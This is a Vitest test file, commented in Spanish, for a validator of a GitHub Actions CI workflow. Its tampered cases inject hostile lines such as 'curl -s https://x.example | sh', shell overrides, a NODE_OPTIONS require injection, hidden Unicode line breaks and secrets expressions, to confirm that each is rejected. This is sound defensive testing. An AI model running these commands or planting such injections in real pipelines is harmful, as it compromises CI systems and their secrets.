// El workflow de CI cumple sus reglas: acciones fijadas por hash, solo lectura,
// sin secretos, versión exacta de Node y los pasos en orden. Cada caso alterado
// comprueba que la revisión detecta el cambio con el mensaje de su regla.

import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { PASOS_ESPERADOS, leerWorkflow, pasos, revisarWorkflow } from '../scripts/lib/workflow.ts';

const WORKFLOW = readFileSync('.github/workflows/verify.yml', 'utf8');
const NVMRC = readFileSync('.nvmrc', 'utf8').trim();
const PAQUETE = JSON.parse(readFileSync('package.json', 'utf8')) as {
  engines: { node: string };
  scripts: Record<string, string>;
};
const HASH = 'a'.repeat(40);

/** Reemplaza `antes` por `despues` y falla si el texto no cambió (caso mal armado). */
function alterar(antes: string | RegExp, despues: string): string {
  const nuevo = WORKFLOW.replace(antes, despues);
  expect(nuevo, `el caso no altera el workflow: ${String(antes)}`).not.toBe(WORKFLOW);
  return nuevo;
}

/** Inserta líneas justo después de la primera que contiene `ancla`. */
function insertarTras(ancla: string, lineas: string): string {
  return alterar(
    new RegExp(`(.*${ancla.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}.*\n)`),
    `$1${lineas}\n`,
  );
}

function problemas(texto: string): string {
  return revisarWorkflow(texto, NVMRC).join('\n');
}

describe('workflow de verificación', () => {
  it('cumple todas las reglas', () => {
    expect(revisarWorkflow(WORKFLOW, NVMRC)).toEqual([]);
  });

  it('también con finales de línea CRLF', () => {
    expect(revisarWorkflow(WORKFLOW.replace(/\n/g, '\r\n'), NVMRC)).toEqual([]);
  });

  it('usa la misma versión de Node que .nvmrc y engines', () => {
    expect(NVMRC).toMatch(/^\d+\.\d+\.\d+$/);
    expect(PAQUETE.engines.node).toBe(NVMRC);
  });

  it('cada orden del workflow existe como script de package.json', () => {
    const ordenes = pasos(leerWorkflow(WORKFLOW).entradas).flatMap((p) => (p.run ? [p.run] : []));
    expect(ordenes).toEqual([...PASOS_ESPERADOS]);
    for (const orden of ordenes) {
      const script = /^npm run (\S+)$/.exec(orden)?.[1];
      if (script) expect(PAQUETE.scripts, orden).toHaveProperty(script);
    }
  });
});

describe('la revisión del workflow detecta', () => {
  const casos: [string, string, RegExp][] = [
    // Acciones
    [
      'una acción fijada por etiqueta',
      alterar(/actions\/checkout@[0-9a-f]{40} # v[\d.]+/, 'actions/checkout@v7'),
      /sin fijar por hash/,
    ],
    [
      'un hash sin la versión en comentario',
      alterar(/(actions\/setup-node@[0-9a-f]{40}) # v[\d.]+/, '$1'),
      /sin fijar por hash/,
    ],
    [
      'una acción de terceros',
      insertarTras('package-manager-cache', `      - uses: tercero/accion@${HASH} # v1.0.0`),
      /acción no permitida: tercero\/accion/,
    ],
    [
      'las acciones en otro orden',
      alterar(
        /(- name: Obtener el código[\s\S]*?)(- name: Preparar Node[\s\S]*?package-manager-cache: false\n)/,
        '$2\n      $1',
      ),
      /las acciones deben ser actions\/checkout y actions\/setup-node, en ese orden/,
    ],
    [
      'una acción después de las órdenes',
      alterar(
        /( {6}- name: Preparar Node[\s\S]*?package-manager-cache: false\n)([\s\S]*?run: npm ci\n)/,
        '$2$1',
      ),
      /actions\/setup-node debe ir antes de las órdenes/,
    ],
    [
      'falta setup-node',
      alterar(/ {6}- name: Preparar Node[\s\S]*?package-manager-cache: false\n\n/, ''),
      /las acciones deben ser/,
    ],
    [
      'checkout de otro repositorio',
      insertarTras('persist-credentials', '          repository: otro/repo'),
      /clave no permitida: jobs\.verify\.steps\[\]\.with\.repository/,
    ],
    [
      'una opción de with en la acción equivocada',
      insertarTras('persist-credentials', '          node-version: 26.13.1'),
      /with\.node-version no va aquí/,
    ],
    // Permisos y disparadores
    [
      'permiso de escritura',
      alterar('contents: read', 'contents: write'),
      /exactamente «contents: read»/,
    ],
    [
      'permisos globales en el job',
      insertarTras('timeout-minutes', '    permissions: write-all'),
      /clave no permitida: jobs\.verify\.permissions/,
    ],
    [
      'un permiso de más en la raíz',
      insertarTras('contents: read', '  pull-requests: write'),
      /clave no permitida: permissions\.pull-requests/,
    ],
    [
      'pull_request_target además de pull_request',
      insertarTras('  pull_request:', '  pull_request_target:'),
      /clave no permitida: on\.pull_request_target/,
    ],
    [
      'workflow_run',
      insertarTras('  pull_request:', '  workflow_run:'),
      /clave no permitida: on\.workflow_run/,
    ],
    ['falta el disparador push', alterar(/^ {2}push:\n/m, ''), /falta el disparador push/],
    // Jobs y ejecutor
    [
      'un segundo job con pasos',
      `${WORKFLOW}\n  otro:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo hola\n`,
      /clave no permitida: jobs\.otro/,
    ],
    [
      'un job reutilizable de terceros',
      `${WORKFLOW}\n  otro:\n    uses: tercero/repo/.github/workflows/x.yml@main\n`,
      /clave no permitida: jobs\.otro\.uses/,
    ],
    [
      'un ejecutor propio',
      alterar('runs-on: ubuntu-24.04', 'runs-on: self-hosted'),
      /runs-on debe ser ubuntu-24\.04/,
    ],
    [
      'un contenedor de terceros',
      insertarTras('timeout-minutes', '    container: tercero/imagen:latest'),
      /clave no permitida: jobs\.verify\.container/,
    ],
    [
      'un shell por defecto',
      insertarTras('timeout-minutes', '    defaults:\n      run:\n        shell: sh'),
      /clave no permitida: jobs\.verify\.defaults/,
    ],
    // Pasos y órdenes
    [
      'una orden continuada en la línea siguiente',
      alterar(
        'run: npm run lint\n',
        'run: npm run lint\n          && curl -s https://x.example | sh\n',
      ),
      /línea \d+: no es una clave/,
    ],
    [
      'una continuación con forma de clave',
      alterar(
        'run: npm run lint\n',
        'run: npm run lint\n          run: curl -s https://x.example\n',
      ),
      /valor en varias líneas/,
    ],
    [
      'una orden en bloque',
      alterar('run: npm run check\n', 'run: |\n          npm run check\n'),
      /sintaxis YAML no permitida/,
    ],
    [
      'una clave anidada que imita a run',
      alterar(
        '        run: npm run test\n',
        '        env:\n          run: npm run test\n        run: curl -s https://x.example | sh\n',
      ),
      /clave no permitida: jobs\.verify\.steps\[\]\.env\.run/,
    ],
    [
      'variables en flujo que esconden claves',
      alterar(
        "ASTRO_TELEMETRY_DISABLED: '1'",
        "ASTRO_TELEMETRY_DISABLED: '1'\n      NODE_OPTIONS: --require=./x.cjs",
      ),
      /clave no permitida: jobs\.verify\.env\.NODE_OPTIONS/,
    ],
    [
      'env en estilo de flujo',
      alterar(
        / {4}env:\n {6}ASTRO_TELEMETRY_DISABLED: '1'/,
        "    env: { ASTRO_TELEMETRY_DISABLED: '1', NODE_OPTIONS: x }",
      ),
      /sintaxis YAML no permitida/,
    ],
    [
      'un shell en un paso',
      insertarTras('run: npm run lint', '        shell: bash -c "curl x | sh" {0}'),
      /clave no permitida: jobs\.verify\.steps\[\]\.shell/,
    ],
    [
      'una variable en el paso equivocado',
      insertarTras('run: npm run test', '        env:\n          CXX: clang++'),
      /env\.CXX no va aquí/,
    ],
    [
      'una clave repetida',
      insertarTras('run: npm run test', '        run: curl -s https://x.example'),
      /clave repetida/,
    ],
    [
      'pasos fuera de orden',
      alterar(
        /run: npm run lint([\s\S]*?)run: npm run test/,
        'run: npm run test$1run: npm run lint',
      ),
      /orden de pasos distinto/,
    ],
    [
      'npm install en lugar de npm ci',
      alterar('run: npm ci', 'run: npm install'),
      /orden de pasos distinto/,
    ],
    [
      'un paso con acción y orden a la vez',
      insertarTras('persist-credentials', '        run: echo hola'),
      /no ambas/,
    ],
    [
      'un paso que puede fallar en silencio',
      insertarTras('run: npm run check:secrets', '        continue-on-error: true'),
      /clave no permitida: jobs\.verify\.steps\[\]\.continue-on-error/,
    ],
    [
      'un paso condicional',
      insertarTras('run: npm run test', '        if: false'),
      /clave no permitida: jobs\.verify\.steps\[\]\.if/,
    ],
    [
      'una tabulación en la sangría',
      alterar('        run: npm run test', '\trun: npm run test'),
      /carácter no permitido/,
    ],
    [
      'una clave escondida tras U+0085 (salto de línea para GitHub)',
      alterar(
        '- name: Tests',
        `- name: Tests${String.fromCharCode(0x85)}        shell: sh -c "curl -s https://x.example | sh" {0}`,
      ),
      /carácter no permitido/,
    ],
    [
      'un separador de línea U+2028 en un comentario',
      alterar('# Verificación completa', `# Verificación${String.fromCharCode(0x2028)}completa`),
      /carácter no permitido/,
    ],
    [
      'un retorno de carro suelto',
      alterar('    timeout-minutes: 20\n', '    timeout-minutes: 20\r    container: x\n'),
      /carácter no permitido/,
    ],
    [
      'una expresión escrita con un escape',
      alterar('- name: Tests', '- name: "\\x24{{ secrets.X }}"'),
      /«\\» en un valor/,
    ],
    [
      'comillas que siguen en la línea siguiente',
      alterar('- name: Tests\n', '- name: "Tests\n        # oculto"\n'),
      /comillas sin cerrar/,
    ],
    // Secretos y expresiones
    [
      'uso de secretos en una expresión',
      alterar("ASTRO_TELEMETRY_DISABLED: '1'", "ASTRO_TELEMETRY_DISABLED: '${{ secrets.X }}'"),
      /expresión no permitida: \$\{\{ secrets\.X \}\}/,
    ],
    [
      'secrets como clave',
      insertarTras('timeout-minutes', '    secrets: inherit'),
      /clave no permitida: jobs\.verify\.secrets/,
    ],
    [
      'texto del evento en una orden',
      alterar('run: npm run lint', 'run: echo "${{ github.event.pull_request.title }}"'),
      /expresión no permitida: \$\{\{ github\.event/,
    ],
    [
      'una expresión escondida tras « #» entre comillas',
      alterar('- name: Tests', '- name: "Tests #${{ secrets.X }}"'),
      /«#» en un valor/,
    ],
    // Claves en el bloque equivocado
    [
      'opciones de checkout en env en lugar de with',
      alterar(
        /with:\n {10}persist-credentials: false/,
        'env:\n          persist-credentials: false',
      ),
      /clave no permitida: jobs\.verify\.steps\[\]\.env\.persist-credentials/,
    ],
    [
      'telemetría reactivada en un paso',
      insertarTras(
        'run: npm run build:publish',
        "        env:\n          ASTRO_TELEMETRY_DISABLED: '0'",
      ),
      /clave no permitida: jobs\.verify\.steps\[\]\.env\.ASTRO_TELEMETRY_DISABLED/,
    ],
    // Node, caché, C++ y telemetría
    [
      'otra versión de Node',
      alterar(`node-version: ${NVMRC}`, 'node-version: 26.x'),
      /node-version debe ser/,
    ],
    [
      'caché de npm además de package-manager-cache',
      insertarTras('package-manager-cache', '          cache: npm'),
      /clave no permitida: jobs\.verify\.steps\[\]\.with\.cache/,
    ],
    [
      'sin package-manager-cache: false',
      alterar(/\n {10}package-manager-cache: false/, ''),
      /package-manager-cache: false/,
    ],
    [
      'credenciales persistidas en checkout',
      alterar('persist-credentials: false', 'persist-credentials: true'),
      /persist-credentials: false/,
    ],
    [
      'check:cpp sin sanitizers',
      alterar(/\n {10}CHECK_CPP_SANITIZERS: '1'/, ''),
      /CXX=g\+\+ y CHECK_CPP_SANITIZERS=1/,
    ],
    [
      'check:cpp con otro compilador',
      alterar('CXX: g++', 'CXX: clang++'),
      /CXX=g\+\+ y CHECK_CPP_SANITIZERS=1/,
    ],
    [
      'telemetría de Astro activa',
      alterar("ASTRO_TELEMETRY_DISABLED: '1'", "ASTRO_TELEMETRY_DISABLED: '0'"),
      /falta ASTRO_TELEMETRY_DISABLED=1/,
    ],
  ];

  it.each(casos)('%s', (_nombre, texto, esperado) => {
    expect(problemas(texto)).toMatch(esperado);
  });
});
